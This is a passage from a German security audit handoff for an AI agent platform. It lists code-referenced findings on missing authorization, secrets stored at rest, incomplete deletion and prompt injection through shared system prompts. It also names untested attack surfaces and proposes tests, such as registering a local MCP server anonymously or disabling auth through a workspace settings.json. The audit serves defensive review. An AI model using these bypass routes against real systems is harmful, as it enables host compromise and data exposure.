  `AbstractJdbcCredentials.java:68-83`; `DatabaseQueryNode.java:19-28`.
- [P2-F018] LLM-Trace schreibt vollständige Requests/Responses, default an,
  ohne Retention. — `application.properties:104-107`;
  `RotatingLlmTrace.java:58-108`; `RetentionService.java` ohne LLM-Purge.
- [P2-F019] Session-Delete kaskadiert nicht über Tool-Outputs, Snapshots,
  Provenance, Approvals, Questions, HumanTasks. — `Engine.java:1460-1473`;
  `AbstractJdbcSessions.java:103-115`; `SessionRetention.java:32-42`.
- [P2-F020] Workspace-Snapshots schließen `settings.json` nicht aus und
  werden bei Session-Delete nicht gelöscht. — `SnapshotService.java:106-153`;
  `AbstractJdbcSnapshots.java:36-54`.
- [P2-F021] SQLite setzt `foreign_keys=ON` nur auf einer Verbindung; der
  JVM-Write-Lock serialisiert alle Transaktionen. — `Sqlite.java:24-64,132-142`;
  `DbConfigSql.java:21-30`.
- [P2-F022] Native+SQLite kann die Postgres-Migrationen ausführen, wenn
  `QUARKUS_FLYWAY_LOCATIONS` nicht gesetzt ist (INFERIERT). —
  `application.properties:26`; `DatabaseMigration.java:55-68`.
- [P2-F023] Tool-Result-Cache speichert vollständige Outcomes im Klartext.
  — `V7__tool_result_cache.sql`; `ToolRuntime.java:246-260`.
- [P2-F024] Undecodable Events werden still übersprungen; Audit liest nur
  `Tool*/Compaction/Execution/Step`; SQL/SQLite-Tool-Outputs liegen im
  Filesystem, `AuditSql` löscht nur die DB-Tabelle. —
  `AbstractJdbcJournal.java:138-150`; `Engine.audit:1607-1621`;
  `StorageFactory.java:171-177`; `AuditSql.java:19-24`.
- [P2-F025] Memory-Operator-Scope nutzt `config.workspace()`, Session-Scope
  nutzt `session.location().directory()`; **Korrektur:** `version()` liest
  die DB-Tabelle `memory_version`, der AtomicLong ist nur Fallback. —
  `MemoryResource.java:259-266`; `ContextBuilder.java:352-360`;
  `AbstractJdbcMemoryStore.java:314-323,510-532`.
- [P2-F026] `Coordinator.run` hat kein `try/finally`; Claim/Active-Eintrag
  können bei Exception leaken. — `Coordinator.java:84-101`.
- [P2-F027] Claim-Takeover nutzt `session.updated()` (5 min), Renew nutzt
  `session_claim.claimed_at` (5 min). — `Engine.java:1986-2010`;
  `ClaimLease.java:19,47-82`; `AbstractJdbcClaims.java:96-110`.
- [P2-F028] Recovery ruft `runPrompt(..., Principal.anonymous())` auf. —
  `QocEngine.java:960-963`; `Engine.java:1408-1413`.
- [P2-F029] EventBus-Unsubscribe ist nicht atomar; SSE lädt die vollständige
  Historie; `JdkProcessRunner` akkumuliert Output ohne Cap. —
  `EventBus.java:24-52`; `HttpApi.java:31-55`;
  `SessionMessageResource.java:39-55`; `JdkProcessRunner.java:132-158`.
- [P2-F030] `Admission` berechnet `enqueuedSeq` aus `lastSeq+1` vor dem
  Append. — `Admission.java:64-68`; `Delivery.java:29-60`.
- [P2-F031] `engine.factory.enabled` wird im Runner nur als System-Property/
  Env gelesen, nicht aus MP-Config. — `application.properties:315`;
  `DefaultNodeDispatcher.java:174-187`; `FactoryData.java:10-50`.
- [P2-F032] Question-`ask` blockiert den Prompt-Slot bis zu 3 Tage; 16 Slots;
  Approval-Expiry startet einen virtuellen Thread pro Approval. —
  `DurableQuestionSource.java:69-81,163-164`;
  `ToolRuntime.java:125-128`; `Engine.java:647-651,1916`;
  `WebApprovalSource.java:96-110`.
- [P2-F033] `WorkflowRunControl` ist in-memory; lokales `tryActivate` schützt
  vor Doppel-Resume, Cross-Instance-Termination nicht. —
  `WorkflowRunControl.java:13-23,50-52`; `WorkflowResource.java:581-638`.
- [P2-F034] `Engine.generateText` ruft den Provider direkt ohne Slots/Budget/
  Audit. — `Engine.java:536-574`; `WorkflowResource.java:255-270`;
  `MemoryResource.java:170-190`.

### Inferenzen

- [P2-I001] **MCP-Management ist der stärkste Host-Kompromittierungspfad.**
  Begründung: fehlende RBAC + ungeprüfte lokale Prozessausführung +
  Persistenz + kein Sandbox-Runner. Evidenz: P2-F001.
- [P2-I002] **Workspace-Schreibzugriff ist faktisch ein Admin-/Host-Recht.**
  Begründung: Projekt-Settings beeinflussen Auth, Proxy-Vertrauen und
  MCP-Prozesse. Evidenz: P2-F002.
- [P2-I003] **Die effektive HTTP-Autorisierung ist „Authentisierung, nicht
  Autorisierung“.** Mehrere ressourcenverwaltende Endpunkte (Agent-Store,
  MCP-Client, Workflow-CRUD) haben keinen Rollencheck, während andere
  Admin verlangen. Evidenz: P2-F001/F003/F005/F007.
- [P2-I004] **Workflow-Autoren sind faktisch Shell-/DB-Benutzer.** Begründung:
  deterministische Nodes führen freie Kommandos/JDBC/Datei-I/O aus, ohne
  Tool-Permission. Evidenz: P2-F007.
- [P2-I005] **Mehrbenutzer-Isolation ist auf der HTTP-Datei-API implementiert,
  aber nicht auf der Agent-Tool-Ebene.** Evidenz: P2-F006.
- [P2-I006] **Der Workspace ist gleichzeitig untrusted Code- und trusted
  Config-Quelle.** Jede Schreibfähigkeit im Workspace wird zur potenziellen
  Rechteausweitung. Evidenz: P2-F002.
- [P2-I007] **Datenlöschung ist nicht GDPR-vollständig.** Session-Delete
  lässt mehrere Artefaktklassen und Approval-/Question-Zeilen zurück.
  Evidenz: P2-F019/F013.
- [P2-I008] **Prompt-Injection ist inhärent,** weil Instruktionen, Skills,
  Memory und Tool-/Web-Outputs denselben Systemprompt teilen; der optionale
  Guardrail prüft nur Tool-Input. Evidenz: P2-F012.
- [P2-I009] **Approval-/Question-Tokens sind zeitlich nicht hart begrenzt.**
  Deadline wird gespeichert, aber bei der Reply-Entscheidung nicht geprüft;
  durable Questions werden nach Neustart nicht rehydriert. Evidenz: P2-F013.
- [P2-I010] **Audit und Tool-Output-Persistenz sind nicht deckungsgleich.**
  Audit liest Event-Typen, die normale Tools nicht schreiben; Tool-Outputs
  liegen je nach Pfad in Filesystem oder DB. Evidenz: P2-F024.
- [P2-I011] **Recovery und Cross-Instance-Control sind die schwächsten
  Lebenszykluspfade.** Anonymer Principal, kein `try/finally`, prozesslokale
  Workflow-Control. Evidenz: P2-F026/F028/F033.
- [P2-I012] **Secret-at-rest ist an mehreren Stellen ungelöst:** Credentials,
  Workflow-JSON, LLM-Trace, Snapshots, Tool-Cache. Evidenz:
  P2-F017/F018/F020/F023.

### Widersprüche zu Phase 1

- **Bestätigt:** `P1-F001`/`P1-F004` (ALWAYS/Approval-Wiring), `P1-F005`
  (Workspace-Trust), `P1-F006` (Workflow-Shell), `P1-F008` (Credentials),
  `P1-F011` (Auth/Ownership), `P1-F012` (Migrationen), `P1-F017`
  (Event/Read-Model), `P1-F018` (Recovery), `P1-F019` (Config).
- **Präzisiert:** `P1-F009` (MCP-Prozess) — der Host nutzt für MCP
  `JdkProcessRunner`, also **keine** Sandbox. `P1-F010` (Egress) — numerische
  IP-Formen/DNS und Remote-MCP ergänzt. `P1-F013` (Capability-Endpoints) —
  Approval single-use, Question nicht. `P1-F024` (Workflow-Control) — lokales
  Doppel-Resume adressiert, Cross-Instance nicht.
- **Korrigiert:** A1 `D-03` („Memory-Version per-JVM“) ist falsch; die DB-
  Tabelle `memory_version` ist maßgeblich. A2 `P2-SEC-14` („AskMode DENY =
  read-only“) ist semantisch falsch.
- **Keine grundsätzliche Widerlegung** der Phase-1-Architektur; die
  Sicherheitsgrenzen sind jedoch deutlich poröser als die Ports-and-Adapters-
  Erzählung vermuten lässt.

### Nicht geprüfte Angriffsflächen

- OIDC-JWKS-/Issuer-/Audience-Validierung und Rollen-Claim-Härtung.
- Basic-/System-Token-Brute-Force, Timing, Lockout und Rate-Limits.
- SQLite-/PostgreSQL-Multi-Instance-, Locking- und Crash-Konsistenz.
- Datenbankverschlüsselung, Backup-Zugriff, RLS und Schlüsselrotation.
- bwrap-Sandbox-Escape, Mount-/Netzwerkisolation und Prozesslimits.
- CSRF/Token-Interception bei Approval-/Question-Mail-Links.
- Prompt-Injection-E2E gegen echte Provider und Guardrail-Wirksamkeit.
- A2A-, ACP- und MCP-OAuth-Protokolldetails; OAuth-State/Callback-
  Validierung.
- React-/Core-UI-XSS, CSP, `sessionStorage`-Token, TUI-Terminal-Injection.
- Native-Image-/GraalVM-Sicherheitsprofile und Deployments.
- Vollständige 54 Factory-Dateien, OpenRewrite, Patch-Policy-Bypässe.
- `oc/` wurde nicht gelesen.

### Empfohlene Test-/Betriebsprüfungen für Phase 3 (max. 10)

1. **MCP-Management-Test:** `POST /api/mcp-client/servers` mit `type=local`
   als anonymer, nicht-admin und admin Nutzer; erwartet 401/403, aktuell
   vermutlich 201. Zusätzlich `engine.addon.mcp.enabled=false` testen.
2. **Workspace-Auth-Bypass-Test:** Projekt-`settings.json` mit
   `security.mode=none` und leerem `auth.password`; unauthentifizierten
   Request gegen `/api/session` senden; erwartet 401, aktuell `localAdmin`.
3. **MCP-Server-IDOR/Inline-Agent:** Zwei Principals;
   `qoc_run_agent_with_config` mit `rolesAllowed:["*"]` und
   `sessionMode=reuse` auf fremder Session; erwartet 403.
4. **`securerest`-Egress-Test:** Fake-Provider/URL; prüfen, ob
   `Authorization: Bearer <oidc-token>` an nicht-allowlistete Ziele geht;
   erwartet kein Raw-Token.
5. **Workflow-Command/DB/File-Test:** Inline-Workflow mit
   `gate_compile_and_unit` und `command:"id"` sowie `DatabaseQueryNode`/
   `FileWriterNode` mit absolutem `workspace_path`; erwartet Block/Sandbox.
6. **Memory-Purge-Isolationstest:** Fakt mit `provenance:session:<victim>`
   anlegen, purgen; prüfen, ob Victim-Tool-Outputs/Provenance unverändert
   bleiben.
7. **Session-Delete-Test:** Session mit Tool-Output, Snapshot, Approval,
   Question und HumanTask löschen; alle Tabellen/Filesystempfade auf 0
   prüfen.
8. **Snapshot-/LLM-Trace-Secret-Test:** `settings.json`/Prompt mit
   Marker-Secret; `snapshot_file` und `llm.log` auf Marker prüfen (erwartet:
   nicht vorhanden/verschlüsselt).
9. **Restart-/Expiry-Test:** Durable Question/Approval mit kurzer Deadline;
   Prozess neu starten, Token nach Deadline einlösen; erwartet 404/410 und
   keine Wiederaufnahme.
10. **SQLite-/Coordinator-Lasttest:** parallele Prompts auf SQLite;
    werfender `ExecutionRunner`; Claim-/Active-Freigabe und FK-Cascade
    prüfen.

### Kontextgrenze für Phase 3

Phase 3 darf als bekannt voraussetzen:

- Die konsolidierte Phase-1-Systemkarte und Domänensemantik (`HANDOFF-1`).
- Das Phase-2-Threat-Modell mit den Trust Boundaries und den 34
  konsolidierten Findings `P2-F001…P2-F034`.
- Die wichtigsten neuen Pfade: MCP-Management-RCE (`P2-F001`),
  Workspace-Auth/RCE (`P2-F002`), MCP-Inline-Agent/IDOR
  (`P2-F003/F004`), Agent-Store/Dateitools (`P2-F005/F006`),
  Workflow-Host-Execution (`P2-F007`), `securerest`-Token-Egress
  (`P2-F008`), SSRF (`P2-F009`), Session-Delete/Secrets
  (`P2-F017-F020`), Approval-/Question-Lifecycle (`P2-F013`),
  Coordinator/Claim/Recovery (`P2-F026-F028`) und Workflow-Control
  (`P2-F033`).
- Die Korrekturen: MCP ist **nicht** sandboxed; Memory-Version ist
  DB-basiert; AskMode `DENY` ist **kein** Read-only; Approval-Token sind
  single-use, Question-Token nicht.
- **Nicht voraussetzen:** Runtime-Exploits, OIDC-Protokollvalidierung,
  DB-At-Rest-Schutz, Multi-Instance-/SQLite-Lastverhalten, UI-XSS/CSP,
  Deployment-Härtung, vollständige Factory-Tiefe. Diese sind in Phase 3 zu
  prüfen.
